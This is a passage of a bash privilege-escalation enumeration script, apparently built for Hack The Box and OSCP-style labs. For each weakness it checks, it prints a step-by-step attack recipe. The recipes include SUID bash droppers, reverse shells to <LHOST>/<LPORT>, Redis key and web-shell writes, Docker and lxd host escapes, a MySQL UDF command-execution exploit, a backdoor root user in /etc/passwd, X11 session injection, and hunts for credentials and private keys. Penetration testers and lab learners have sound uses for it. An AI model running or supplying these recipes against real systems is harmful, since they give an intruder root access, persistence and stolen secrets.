            "# =========================================================\n# METHOD A -- SUID BASH VIA SERVICE (FASTEST -- TRY FIRST)\n# =========================================================\n# [TARGET] Edit $svc -> set ExecStart=:\n#          ExecStart=/bin/bash -c 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash'\n# [TARGET] systemctl daemon-reload\n# [TARGET] systemctl restart $(basename $svc)\n# [TARGET] /tmp/rootbash -p\n#\n# =========================================================\n# METHOD B -- REVERSE SHELL VIA SERVICE\n# =========================================================\n# [KALI]   nc -lvnp <LPORT>\n# [TARGET] Edit $svc -> set ExecStart=:\n#          ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'\n# [TARGET] systemctl daemon-reload\n# [TARGET] systemctl restart $(basename $svc)\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
    done < <(_hpe_timeout 30 find /etc/systemd/ /lib/systemd/ /usr/lib/systemd/ -writable -name "*.service" ! -path "*/generator*" 2>/dev/null)

    # Writable $PATH dirs
    check_budget || return 0
    local d IFS_OLD="$IFS"; IFS=':'
    for d in $PATH; do
        IFS="$IFS_OLD"; [ -d "$d" ] && [ -w "$d" ] && \
            add_finding "P5" "WRITABLE_PATH_DIR" "CRITICAL" 92 "Writable \$PATH dir: $d" "Plant trojan" \
                "# =========================================================\n# METHOD A -- PATH HIJACK TROJAN (TRY FIRST)\n# =========================================================\n# [TARGET] printf '#!/bin/bash\\ncp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\\n' > '$d/<target-cmd>'\n# [TARGET] chmod +x '$d/<target-cmd>'\n#          (wait for root to run <target-cmd>, or trigger via cron/service)\n# [TARGET] /tmp/rootbash -p\n#\n# =========================================================\n# METHOD B -- REVERSE SHELL TROJAN\n# =========================================================\n# [KALI]   nc -lvnp <LPORT>\n# [TARGET] printf '#!/bin/bash\\nbash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\\n' > '$d/<target-cmd>'\n# [TARGET] chmod +x '$d/<target-cmd>'\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
        IFS=':'
    done; IFS="$IFS_OLD"

    # World-writable dirs without sticky bit
    check_budget || return 0
    local wd count=0
    while IFS= read -r wd; do
        [ -z "$wd" ] && continue; count=$((count+1)); [ "$count" -gt 30 ] && break
        add_finding "P5" "WORLD_WRITABLE_NOSTICKY" "MEDIUM" 50 "World-writable no sticky: $wd" \
                "Race conditions" \
                "# DETECTION: find / -type d -perm -0002 ! -perm -1000 2>/dev/null\n# [TARGET] ls -la '$wd'\n#\n# METHOD A -- Plant trojan script:\n#   [TARGET] echo '#!/bin/bash' > '$wd'/svc.sh\n#   [TARGET] echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> '$wd'/svc.sh\n#   [TARGET] chmod +x '$wd'/svc.sh\n#   Wait for root process or cron to execute from this dir\n#   [TARGET] /tmp/rootbash -p\n#\n# NEXT STEPS: check if cron/services use this directory"
    done < <(_hpe_timeout 30 find / -type d -perm -0002 ! -perm -1000 2>/dev/null)
}

# ==============================================================================
# P5b: CRITICAL PATH OWNERSHIP
# ==============================================================================
enum_critical_ownership() {
    write_section "P5b: CRITICAL PATH OWNERSHIP"
    check_budget || return 0

    local critical_paths=(/etc/passwd /etc/shadow /etc/gshadow /etc/group /etc/sudoers /etc/crontab /etc/ssh/sshd_config /etc/ld.so.conf /etc/ld.so.preload /etc/exports)
    local path meta mode uid gid bits
    for path in "${critical_paths[@]}"; do
        [[ -e "$path" && ! -L "$path" ]] || continue
        meta="$(stat -c '%a %u %g' -- "$path" 2>/dev/null)" || continue
        read -r mode uid gid <<< "$meta"; [[ -n "$mode" ]] || continue
        bits=$((8#$mode))
        [[ "$uid" != "0" ]] && add_finding "P5" "NONROOT_OWNER" 80 "$path owned by uid=$uid (expected root)" \
            "Non-root owner on critical path" "# DETECTION: stat -c '%U %G %a' $path\n# [TARGET] ls -la $path\n# [TARGET] id $uid\n#\n# METHOD A -- If you ARE uid=$uid or can su to them:\n#   [TARGET] Modify $path to inject backdoor\n#   [TARGET] echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> $path\n#\n# NEXT STEPS: check if cron runs $path as root (crontab -l; ls /etc/cron.*)"
        (( bits & 2 )) && add_finding "P5" "WORLD_WRITABLE_CRITICAL" 95 "$path is world-writable (mode=$mode)" \
            "World-writable critical path" "# DETECTION: stat -c '%a %U %G' $path\n# [TARGET] ls -la $path\n#\n# METHOD A -- Backdoor the file/directory:\n#   [TARGET] If $path is a script: inject 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash'\n#   [TARGET] If $path is /etc/passwd: echo 'hacker:\$1\$xyz:0:0::/root:/bin/bash' >> $path && su hacker\n#   [TARGET] If $path is a config: modify to gain access\n#\n# METHOD B -- Replace binary:\n#   [TARGET] mv $path ${path}.bak\n#   [TARGET] cp /bin/bash $path && chmod +s $path\n#\n# NEXT STEPS: whoami, cat /root/proof.txt"
        (( bits & 16 )) && [[ "$gid" != "0" ]] && add_finding "P5" "GROUP_WRITABLE_CRITICAL" 75 "$path group-writable (gid=$gid, mode=$mode)" \
            "Non-root group has write access" "# DETECTION: stat -c '%a %U %G' $path\n# [TARGET] ls -la $path\n# [TARGET] getent group $gid\n# [TARGET] id   (check if current user is in gid=$gid)\n#\n# METHOD A -- If current user is in group $gid:\n#   [TARGET] Modify $path to inject backdoor\n#   [TARGET] If script: append 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash'\n#   [TARGET] Wait for root cron/service to run it, then: /tmp/rootbash -p\n#\n# NEXT STEPS: check /etc/crontab, /etc/cron.d/* for references to $path"
    done

    # /etc/exports deep analysis
    check_budget || return 0
    if [ -r /etc/exports ]; then
        local eline share opts
        while IFS= read -r eline; do
            printf '%s\n' "$eline" | grep -Eq '^[[:space:]]*#|^[[:space:]]*$' && continue
            share="$(printf '%s' "$eline" | awk '{print $1}')"; [ -z "$share" ] && continue
            opts="${eline#"$share"}"
            printf '%s' "$opts" | grep -qi 'no_root_squash' && add_finding "P5" "NFS_NO_ROOT_SQUASH" "CRITICAL" 95 "NFS no_root_squash: $share" \
                "Remote root preserved" "# === NFS no_root_squash -> root ===\n# On attacker AS ROOT (local uid 0 is preserved on the export - that is the whole point):\n#   mkdir -p /tmp/nfs\n#   mount -t nfs <TARGET>:$share /tmp/nfs\n# VARIANT B (persistent SUID bash):\n#   cp /bin/bash /tmp/nfs/rootbash && chmod 4755 /tmp/nfs/rootbash   # best: copy the TARGET's own /bin/bash if glibc differs\n#   on target (any user):  /tmp/nfs/rootbash -p      # -p keeps euid=0, else bash drops privs\n# VARIANT A (connect-back): stage a root-owned setuid wrapper on the share that execs\n#   bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1   (listener: nc -lvnp <LPORT>) ; then  umount /tmp/nfs"
            printf '%s' "$opts" | grep -qi 'no_all_squash' && add_finding "P5" "NFS_NO_ALL_SQUASH" "HIGH" 80 "NFS no_all_squash: $share" \
                "Client UIDs preserved" "# DETECTION: cat /etc/exports | grep no_all_squash\n# [KALI] showmount -e <TARGET>\n#\n# METHOD A -- Create files as any UID:\n#   [KALI] mkdir /tmp/nfs && mount -t nfs <TARGET>:$share /tmp/nfs\n#   [KALI] useradd -u <target_uid> fakeuser   (match target user UID)\n#   [KALI] su fakeuser -c 'echo backdoor > /tmp/nfs/authorized_keys'\n#\n# NEXT STEPS: combine with no_root_squash for SUID drop"
            printf '%s' "$opts" | grep -qi 'insecure' && add_finding "P5" "NFS_INSECURE" "MEDIUM" 60 "NFS insecure: $share" \
                "Connections from ports > 1024 allowed" "# DETECTION: cat /etc/exports | grep insecure\n# [KALI] showmount -e <TARGET>\n# Allows mount from unprivileged port (>1024) -- easier to exploit from non-root attacker box\n#\n# METHOD A -- Mount from unprivileged port:\n#   [KALI] mount -t nfs -o port=2049 <TARGET>:$share /tmp/nfs\n#\n# NEXT STEPS: combine with no_root_squash for full exploit"
            [ -d "$share" ] && [ -w "$share" ] && add_finding "P5" "NFS_EXPORT_DIR_WRITABLE" "HIGH" 76 "Writable NFS export: $share" \
                "Can tamper with served files" "# DETECTION: ls -la '$share' && touch '$share'/.writetest && rm '$share'/.writetest\n#\n# METHOD A -- Plant backdoor in export:\n#   [TARGET] echo '#!/bin/bash' > '$share'/backdoor.sh\n#   [TARGET] echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> '$share'/backdoor.sh\n#   [TARGET] chmod +x '$share'/backdoor.sh\n#\n# NEXT STEPS: check if cron/services read from $share"
        done < /etc/exports
    fi
}

# ==============================================================================
# P6: NETWORK + SERVICES
# ==============================================================================
enum_network() {
    write_section "P6: NETWORK + SERVICES"
    check_budget || return 0

    write_track "6A: Listening ports"
    local listen_all; listen_all="$(ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null)"
    printf '%s\n' "$listen_all"

    local port svc_name svc_score svc_ref
    for port in 3306 6379 27017 11211 2375 6443 5432 9200; do
        printf '%s\n' "$listen_all" | grep -Eq "[:.]${port}[[:space:]]" || continue
        case $port in
            3306) svc_name="MySQL"; svc_score=70; svc_ref="# mysql -u root (empty password)" ;;
            6379) svc_name="Redis"; svc_score=75; svc_ref="# === Redis no-auth -> root (both variants) ===\n# --- VARIANT A: SSH authorized_keys write (persistent root) ---\n#   On attacker:  ssh-keygen -t ed25519 -f ./redis_key -N ''\n#   Pad so RDB wrapper bytes land on their own lines:  (echo; echo; cat redis_key.pub; echo; echo) > key.txt\n#   redis-cli -h <TARGET> flushall\n#   cat key.txt | redis-cli -h <TARGET> -x set sshkey\n#   redis-cli -h <TARGET> config set dir /root/.ssh/\n#   redis-cli -h <TARGET> config set dbfilename authorized_keys\n#   redis-cli -h <TARGET> save\n#   ssh -i ./redis_key root@<TARGET>      # needs redis running as root + /root/.ssh writable\n# --- VARIANT B: web-shell write (writable, web-served docroot) ---\n#   redis-cli -h <TARGET> config set dir /var/www/html\n#   redis-cli -h <TARGET> config set dbfilename shell.php\n#   redis-cli -h <TARGET> set x '<?php system(\$_GET[0]); ?>'\n#   redis-cli -h <TARGET> save\n#   curl 'http://<TARGET>/shell.php?0=id'" ;;
            27017) svc_name="MongoDB"; svc_score=68; svc_ref="# mongo   # often no auth" ;;
            11211) svc_name="Memcached"; svc_score=45; svc_ref="# echo 'stats' | nc 127.0.0.1 11211" ;;
            2375) svc_name="Docker API"; svc_score=92; svc_ref="# Docker API (TCP 2375, no TLS) -> host root.\n#   Recon:  curl -s http://127.0.0.1:2375/containers/json\n#   Pull:   curl -s -X POST 'http://127.0.0.1:2375/images/create?fromImage=alpine&tag=latest'\n# VARIANT B (persistent SUID bash on host):\n#   curl -s -X POST -H 'Content-Type: application/json' -d '{\"Image\":\"alpine\",\"Cmd\":[\"/bin/sh\",\"-c\",\"cp /bin/bash /host/tmp/rootbash; chmod +s /host/tmp/rootbash\"],\"HostConfig\":{\"Binds\":[\"/:/host\"]}}' 'http://127.0.0.1:2375/containers/create?name=pe'\n#   curl -s -X POST http://127.0.0.1:2375/containers/pe/start\n#   then on host:  /tmp/rootbash -p\n# VARIANT A (reverse shell, nc -lvnp <LPORT>): use Cmd [\"/bin/sh\",\"-c\",\"bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\"]" ;;
            6443) svc_name="Kubernetes API"; svc_score=72; svc_ref="# kubectl -s https://127.0.0.1:6443 get pods" ;;
            5432) svc_name="PostgreSQL"; svc_score=66; svc_ref="# psql -U postgres -h 127.0.0.1" ;;
            9200) svc_name="Elasticsearch"; svc_score=48; svc_ref="# curl http://127.0.0.1:9200/_cat/indices" ;;
        esac
        add_finding "P6" "SVC_${svc_name}" "HIGH" $svc_score "$svc_name on port $port" "Internal service listening" "$svc_ref"
    done

    check_budget || return 0
    write_track "6C: Network info"
    ip a 2>/dev/null || ifconfig 2>/dev/null
    ip route 2>/dev/null || route -n 2>/dev/null

    check_budget || return 0
    if [ -r /etc/exports ]; then
        local eline share
        while IFS= read -r eline; do
            echo "$eline" | grep -qi 'no_root_squash' || continue
            share="$(echo "$eline" | awk '{print $1}')"
            add_finding "P6" "NFS_NO_ROOT_SQUASH" "CRITICAL" 95 "NFS no_root_squash: $share" "Remote root can drop SUID binary" \
                "# === NFS no_root_squash -> root ===\n# On attacker AS ROOT (local uid 0 is preserved on the export - that is the whole point):\n#   mkdir -p /tmp/nfs\n#   mount -t nfs <TARGET>:$share /tmp/nfs\n# VARIANT B (persistent SUID bash):\n#   cp /bin/bash /tmp/nfs/rootbash && chmod 4755 /tmp/nfs/rootbash   # best: copy the TARGET's own /bin/bash if glibc differs\n#   on target (any user):  /tmp/nfs/rootbash -p      # -p keeps euid=0, else bash drops privs\n# VARIANT A (connect-back): stage a root-owned setuid wrapper on the share that execs\n#   bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1   (listener: nc -lvnp <LPORT>) ; then  umount /tmp/nfs"
        done < /etc/exports
    fi
}

# ==============================================================================
# P6b: SSHD CONFIG AUDIT
# ==============================================================================
enum_sshd_config() {
    check_budget || return 0
    local cfg="/etc/ssh/sshd_config"
    [ -e "$cfg" ] || return 0
    [ -r "$cfg" ] || return 0

    write_section "P6b: SSHD CONFIG AUDIT"

    local sline val
    while IFS= read -r sline; do
        sline="${sline%%#*}"; sline="$(echo "$sline" | xargs 2>/dev/null)"; [ -z "$sline" ] && continue
        case "$sline" in
            PermitRootLogin*yes*) add_finding "P6" "SSHD_PERMIT_ROOT_LOGIN" 55 "PermitRootLogin yes" "Direct root SSH if creds found" "# =========================================================\n# METHOD A -- SSH AS ROOT (IF CREDS KNOWN)\n# =========================================================\n# [KALI]   ssh root@<TARGET>\n# [KALI]   sshpass -p '<password>' ssh root@<TARGET>\n#\n# METHOD B -- SSH WITH STOLEN KEY\n# [KALI]   chmod 600 id_rsa && ssh -i id_rsa root@<TARGET>\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt" ;;
            PermitEmptyPasswords*yes*) add_finding "P6" "SSHD_PERMIT_EMPTY_PASSWORDS" 85 "PermitEmptyPasswords yes" "Accounts with empty passwords can SSH" "# =========================================================\n# METHOD A -- FIND AND USE EMPTY-PASSWORD ACCOUNTS\n# =========================================================\n# [TARGET] awk -F: '\''($2=="" || $2=="!"){print $1}'\'' /etc/shadow\n# [KALI]   ssh <user>@<TARGET>  (press Enter at password prompt)\n#\n# NEXT STEPS:\n#   - Check if user has sudo rights: sudo -l\n#   - cat /root/proof.txt" ;;
            PasswordAuthentication*) val="${sline##*[[:space:]]}"; write_track "sshd: PasswordAuthentication=$val" ;;
            AuthorizedKeysFile*) val="${sline#AuthorizedKeysFile}"; write_track "sshd: AuthorizedKeysFile=$(echo "$val" | xargs)" ;;
        esac
    done < "$cfg"
}

# ==============================================================================
# P7: SERVICE + PROCESS ENUMERATION
# ==============================================================================
enum_processes() {
    write_section "P7: SERVICE + PROCESS ENUMERATION"
    check_budget || return 0

    local ps_all; ps_all="$(ps auxww 2>/dev/null)"
    local cred_procs
    cred_procs="$(printf '%s\n' "$ps_all" | grep -iE 'pass|password|secret|token' | grep -ivE 'grep|gpg-agent|ssh-agent')"
    [ -n "$cred_procs" ] && add_finding "P7" "PROC_CMDLINE_CREDS" "HIGH" 70 "Credentials on command line" "Processes expose secrets via ps" "# DETECTION: ps auxww | grep -iE 'pass|secret|token|key|mysql.*-p'\n#\n# METHOD A -- Extract and reuse credentials:\n#   [TARGET] ps auxww   (look for -p, --password=, -u, --user= flags)\n#   [TARGET] Extract username and password from command line\n#   [TARGET] su <username>   (try the found password)\n#\n# METHOD B -- Try creds across services:\n#   [KALI] nxc ssh <TARGET> -u <username> -p <password>\n#   [TARGET] mysql -u <username> -p<password>\n#\n# NEXT STEPS: sudo -l with found credentials, check for password reuse"

    [ -S /var/run/docker.sock ] && [ -w /var/run/docker.sock ] && \
        add_finding "P7" "DOCKER_SOCKET_WRITABLE" "CRITICAL" 97 "/var/run/docker.sock writable" "Instant root via host mount" "# docker run -v /:/host --rm -it alpine chroot /host sh"

    printf '%s' " $_HPE_GROUPS " | grep -qE ' lxd | lxc ' && \
        add_finding "P7" "LXD_GROUP" "CRITICAL" 96 "User in lxd/lxc group" "Root via privileged container" "# === lxd/lxc group -> host root ===\n# 1) Need an image. If none present, import a tiny Alpine image:\n#      lxc image import ./alpine.tar.gz --alias alpine   # build on Kali (distrobuilder), or: lxc image copy images:alpine/3.18 local: --alias alpine\n# 2) lxc init alpine privesc -c security.privileged=true\n# 3) lxc config device add privesc hostroot disk source=/ path=/mnt/root recursive=true\n# 4) lxc start privesc\n# 5) lxc exec privesc /bin/sh\n# 6) inside container:  cd /mnt/root   -> full host filesystem, writable as root\n# VARIANT B (persistent): cp /mnt/root/bin/bash /mnt/root/tmp/rootbash; chmod +s /mnt/root/tmp/rootbash   (on host: /tmp/rootbash -p)\n# VARIANT A (reverse shell): lxc exec privesc -- /bin/sh -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'   (nc -lvnp <LPORT>)\n# (first use may need 'lxd init'; add '--project default' if lxc errors)"

    check_budget || return 0
    local sockdir rootsock
    for sockdir in /run/screen /var/run/screen /tmp/tmux-0; do
        [ -d "$sockdir" ] || continue
        rootsock="$(ls -la "$sockdir" 2>/dev/null | awk '$3=="root"')"
        [ -n "$rootsock" ] && add_finding "P7" "ROOT_MUX_SESSION" "HIGH" 74 "Root screen/tmux: $sockdir" "May be attachable" "# DETECTION: ls -la /var/run/screen/ /tmp/tmux-*/\n#\n# METHOD A -- Attach to root screen session:\n#   [TARGET] screen -ls   (list sessions)\n#   [TARGET] screen -x root/<session_name>\n#\n# METHOD B -- Attach to root tmux session:\n#   [TARGET] tmux ls\n#   [TARGET] tmux attach -t <session_name>\n#\n# NEXT STEPS: if attached, you are root -- whoami, cat /root/proof.txt"
    done

    printf '%s\n' "$ps_all" | awk '$1=="root"' | grep -qwE 'mysqld|mariadbd' && \
        add_finding "P7" "MYSQL_AS_ROOT" "HIGH" 72 "mysqld running as root" "UDF path" \
            "# mysqld as root -> OS root via UDF (raptor_udf2). Needs DB admin creds + FILE priv. See P37.\n# 1) Build on Kali:  gcc -g -c raptor_udf2.c; gcc -g -shared -o raptor_udf2.so raptor_udf2.o -lc   (src: searchsploit 1518.c)\n# 2) mysql as root:  select @@plugin_dir; select @@secure_file_priv;\n#    use mysql; create table foo(line blob);\n#    insert into foo values(load_file('/tmp/raptor_udf2.so'));\n#    select * from foo into dumpfile '<plugin_dir>/raptor_udf2.so';\n#    create function do_system returns integer soname 'raptor_udf2.so';\n# VARIANT B: select do_system('cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash'); system /tmp/rootbash -p\n# VARIANT A: select do_system('bash -c \"bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\"');   (nc -lvnp <LPORT>)"

    local wr
    for wr in /var/www/html /var/www /srv/www; do
        [ -d "$wr" ] && [ -w "$wr" ] && add_finding "P7" "WRITABLE_WEBROOT" "HIGH" 68 "Writable webroot: $wr" "Drop webshell" "# echo '<?php system(\$_GET[cmd]); ?>' > $wr/s.php"
    done
}

enum_interpreter_module_hijack() {
    write_section "P10B: INTERPRETER MODULE PATH HIJACK"
    check_budget || return 0

    local d

    # --- Python sys.path ---------------------------------------------------
    local pypath
    pypath="$(python3 -c 'import sys
for p in sys.path:
    if p:
        print(p)' 2>/dev/null)"
    [ -z "$pypath" ] && pypath="$(python -c 'import sys
for p in sys.path:
    if p:
        print(p)' 2>/dev/null)"
    if [ -n "$pypath" ]; then
        while IFS= read -r d; do
            [ -z "$d" ] && continue
            if [ -d "$d" ] && [ -w "$d" ]; then
                add_finding "P10B" "PYTHON_PATH_WRITABLE" 88 "Writable Python sys.path dir: $d" \
                    "Detection: python3 sys.path + test -w | Plant a .py module here; imported by any root-run Python script" \
                    "# echo 'import os; os.system(\"/bin/bash\")' > $d/<module_name>.py\n# Wait for root Python script to import it"
            fi
        done <<< "$pypath"
    else
        track_gap "P10B: no Python interpreter found for sys.path enumeration"
    fi

    check_budget || return 0

    # --- Perl @INC ---------------------------------------------------------
    local perlinc
    perlinc="$(perl -e 'print join("\n", @INC)' 2>/dev/null)"
    if [ -n "$perlinc" ]; then
        while IFS= read -r d; do
            # Perl's "." (cwd) entry is represented as an empty string in older
            # builds; treat it as the current directory.
            [ -z "$d" ] && d="."
            if [ -d "$d" ] && [ -w "$d" ]; then
                add_finding "P10B" "PERL_INC_WRITABLE" 85 "Writable Perl @INC dir: $d" \
                    "Detection: perl @INC + test -w" \
                    "# Plant a .pm module that executes commands when imported\n# echo 'system(\"/bin/bash\");1;' > $d/<Module>.pm"
            fi
        done <<< "$perlinc"
    fi

    check_budget || return 0

    # --- Ruby $LOAD_PATH ---------------------------------------------------
    local rubypath
    rubypath="$(ruby -e '$LOAD_PATH.each{|p| puts p}' 2>/dev/null)"
    if [ -n "$rubypath" ]; then
        while IFS= read -r d; do
            [ -z "$d" ] && continue
            if [ -d "$d" ] && [ -w "$d" ]; then
                add_finding "P10B" "RUBY_LOADPATH_WRITABLE" 85 "Writable Ruby \$LOAD_PATH dir: $d" \
                    "Detection: ruby \$LOAD_PATH + test -w" \
                    "# Plant a .rb module imported by a root-run Ruby script\n# echo 'system(\"/bin/bash\")' > $d/<module>.rb"
            fi
        done <<< "$rubypath"
    fi

    check_budget || return 0

    # --- Node.js: writable node_modules directories ------------------------
    local nm
    while IFS= read -r nm; do
        [ -z "$nm" ] && continue
        if [ -d "$nm" ] && [ -w "$nm" ]; then
            add_finding "P10B" "NODE_MODULES_WRITABLE" 82 "Writable node_modules: $nm" \
                "Detection: find node_modules + test -w" \
                "# Plant/overwrite a malicious npm package required by a root-run Node script"
        fi
    done < <(safe_find 30 / -maxdepth 5 -name node_modules -type d 2>/dev/null | head -10)
}

# ==============================================================================
# P7B: VNC / X11 SESSION DETECTION
# Covers the Poison (HTB) vector: root VNC bound to localhost + a recoverable
# .vnc/passwd file (fixed-DES, trivially reversible), plus X11 session hijack
# via readable .Xauthority of other users.
# ==============================================================================
enum_vnc_x11_sessions() {
    write_section "P7B: VNC / X11 SESSION DETECTION"
    check_budget || return 0

    local me
    me="${CURRENT_USER:-$(id -un 2>/dev/null || whoami 2>/dev/null)}"

    # --- Running VNC servers (especially root-owned) -----------------------
    local vnc_procs
    vnc_procs="$(ps auxww 2>/dev/null | grep -iE 'vnc|Xvnc|x11vnc|tigervnc' | grep -v grep)"
    if [ -n "$vnc_procs" ]; then
        if printf '%s\n' "$vnc_procs" | awk '$1=="root"' | grep -q .; then
            add_finding "P7B" "VNC_ROOT_SESSION" 82 "VNC server running as root" \
                "Detection: ps aux | grep vnc (root-owned)" \
                "# Find VNC password file: find / -name 'passwd' -path '*/.vnc/*' 2>/dev/null\n# Crack: vncpwd <file> (DES key is static/known)\n# Connect: vncviewer 127.0.0.1:<port> -passwd <cracked>"
        fi

        # Localhost-bound VNC => SSH tunnel required for access
        if printf '%s\n' "$vnc_procs" | grep -qE '(-localhost|-nolisten)'; then
            write_track "VNC bound to localhost only — SSH tunnel required for access"
        fi
    fi

    check_budget || return 0

    # --- VNC password files (reversibly encrypted, fixed DES key) ----------
    local vnc_pwd
    while IFS= read -r vnc_pwd; do
        [ -z "$vnc_pwd" ] && continue
        if [ -r "$vnc_pwd" ]; then
            add_finding "P7B" "VNC_PASSWD_FILE" 78 "Readable VNC password file: $vnc_pwd" \
                "Detection: find -name passwd -path '*vnc*' + test -r" \
                "# VNC passwords use a fixed DES key — trivially reversible:\n# vncpwd $vnc_pwd\n# OR: python3 -c 'import d3des; ...' (d3des module)\n# OR: echo <hex> | xxd -r -p | openssl enc -des-cbc -nopad -d -K <fixed_key>"
        fi
    done < <(safe_find 25 / -name 'passwd' -path '*vnc*' -type f 2>/dev/null; safe_find 25 / -path '*/.vnc/passwd' -type f 2>/dev/null)

    check_budget || return 0

    # --- X11 session hijack: readable .Xauthority of OTHER users -----------
    local xauth xowner
    while IFS= read -r xauth; do
        [ -z "$xauth" ] && continue
        [ -r "$xauth" ] || continue
        xowner="$(stat -c '%U' "$xauth" 2>/dev/null)"
        [ "$xowner" = "$me" ] && continue   # skip our own
        add_finding "P7B" "XAUTHORITY_READABLE" 75 "Readable .Xauthority of user $xowner: $xauth" \
            "Detection: find .Xauthority + test -r + stat owner" \
            "# export XAUTHORITY=$xauth\n# export DISPLAY=:0   (or :1)\n# xwd -root -screen -display :0 | convert - /tmp/screenshot.png\n# xdotool type / key   (inject into their session)"
    done < <(safe_find 25 /home /root /tmp -name '.Xauthority' -type f 2>/dev/null)

    # --- X11 DISPLAY reachable from this session ---------------------------
    if [ -n "$DISPLAY" ]; then
        write_track "DISPLAY is set: $DISPLAY"
        if command -v xdpyinfo >/dev/null 2>&1; then
            if xdpyinfo -display "$DISPLAY" >/dev/null 2>&1; then
                write_track "X11 display $DISPLAY is accessible from this session"
            fi
        fi
    fi
}

# ==============================================================================
# P7C: ATTACHABLE ROOT SCREEN/TMUX SESSIONS
# Enhancement over v1.1's ROOT_MUX_SESSION: verify the socket is actually
# readable/writable (i.e. potentially attachable), not merely present.
# Covers Valentine (HTB) /.devs/dev_sess tmux-as-root style sockets.
# ==============================================================================
enum_root_mux_attachable() {
    write_section "P7C: ATTACHABLE ROOT SCREEN/TMUX SESSIONS"
    check_budget || return 0

    local me
    me="${CURRENT_USER:-$(id -un 2>/dev/null || whoami 2>/dev/null)}"

    local sock sowner sdir tdir

    # --- Screen sessions ---------------------------------------------------
    if command -v screen >/dev/null 2>&1; then
        for sdir in /run/screen /var/run/screen /tmp; do
            check_budget || return 0
            [ -d "$sdir" ] || continue
            # Screen stores per-user dirs (S-<user>) containing session sockets.
            while IFS= read -r sock; do
                [ -z "$sock" ] && continue
                sowner="$(stat -c '%U' "$sock" 2>/dev/null)"
                [ "$sowner" = "$me" ] && continue   # skip our own
                if [ -r "$sock" ] || [ -w "$sock" ]; then
                    add_finding "P7C" "ROOT_SCREEN_ATTACHABLE" 88 "Attachable screen session owned by $sowner: $sock" \
                        "Detection: find screen sockets + stat owner + test -rw" \
                        "# screen -x $sowner/<session_name>   (attach to their session)\n# If multiuser: screen -x $sowner/   (list/attach their sessions)"
                fi
            done < <(safe_find 20 "$sdir" \( -type s -o \( -type d -name 'S-*' \) \) 2>/dev/null | head -20)
        done
    fi

    # --- Tmux sessions -----------------------------------------------------
    if command -v tmux >/dev/null 2>&1; then
        # Default socket location: /tmp/tmux-<uid>/default (uid 0 = root)
        for tdir in /tmp/tmux-0 /run/tmux; do
            check_budget || return 0
            [ -d "$tdir" ] || continue
            while IFS= read -r sock; do
                [ -z "$sock" ] && continue
                if [ -r "$sock" ] || [ -w "$sock" ]; then
                    add_finding "P7C" "ROOT_TMUX_ATTACHABLE" 88 "Attachable root tmux socket: $sock" \
                        "Detection: find tmux sockets + test -rw" \
                        "# tmux -S $sock attach\n# Instant root shell if the session is interactive"
                fi
            done < <(safe_find 20 "$tdir" -type s 2>/dev/null | head -20)
        done

        check_budget || return 0

        # Hidden / non-standard root sockets (Valentine HTB: /.devs/dev_sess)
        while IFS= read -r sock; do
            [ -z "$sock" ] && continue
            sowner="$(stat -c '%U' "$sock" 2>/dev/null)"
            if [ "$sowner" = "root" ] && { [ -r "$sock" ] || [ -w "$sock" ]; }; then
                add_finding "P7C" "ROOT_TMUX_HIDDEN" 90 "Hidden root tmux/screen socket: $sock" \
                    "Detection: find hidden tmux/screen sockets (non-standard paths)" \
                    "# tmux -S $sock attach   (instant root shell)"
            fi
        done < <(safe_find 25 / -maxdepth 3 -type s \( -name '*sess*' -o -name '*tmux*' -o -name '*screen*' \) 2>/dev/null | head -10)
    fi
}


# ==============================================================================
# P8: INTERESTING FILES + CREDENTIALS
# ==============================================================================
enum_interesting_files() {
    write_section "P8: INTERESTING FILES + CREDENTIALS"
    check_budget || return 0

    local f
    while IFS= read -r f; do [ -r "$f" ] && add_finding "P8" "WP_CONFIG" "HIGH" 68 "$f" "WordPress DB creds" "# grep -E 'DB_USER|DB_PASSWORD' $f"; done < <(safe_find 30 / -name wp-config.php -type f 2>/dev/null)
    while IFS= read -r f; do [ -r "$f" ] && add_finding "P8" "MY_CNF" "HIGH" 66 "$f" "MySQL saved creds" "# cat $f"; done < <(safe_find 20 / -name .my.cnf -type f 2>/dev/null)
    while IFS= read -r f; do [ -r "$f" ] && add_finding "P8" "TOMCAT_USERS" "HIGH" 66 "$f" "Tomcat manager creds" "# grep -i 'user\|password' $f"; done < <(safe_find 20 / -name tomcat-users.xml -type f 2>/dev/null)

    check_budget || return 0
    local _pk_f _pk_hdr _pk_enc _pk_kind _pk_score
    while IFS= read -r _pk_f; do
        [ -r "$_pk_f" ] && [ -f "$_pk_f" ] || continue
        # Skip CA cert stores
        case "$_pk_f" in /etc/ssl/certs/*|/usr/share/ca-certificates/*|/usr/lib/ssl/*|/etc/pki/*) continue ;; esac
        # Must contain actual private key header
        _pk_hdr="$(head -n 12 "$_pk_f" 2>/dev/null)"
        printf '%s\n' "$_pk_hdr" | grep -Eq -- '-----BEGIN ([A-Z0-9]+ )?PRIVATE KEY-----|-----BEGIN OPENSSH PRIVATE KEY-----' || continue
        _pk_kind="PRIVATE_KEY"; _pk_score=80
        case "${_pk_f##*/}" in id_rsa|id_ecdsa|id_ed25519|id_dsa) _pk_kind="SSH_PRIVATE_KEY"; _pk_score=85 ;; esac
        _pk_enc=""
        if printf '%s\n' "$_pk_hdr" | grep -Eq 'ENCRYPTED|Proc-Type:.*ENCRYPTED|bcrypt'; then
            _pk_enc=" (ENCRYPTED - crack with ssh2john)"; _pk_score=$(( _pk_score - 15 ))
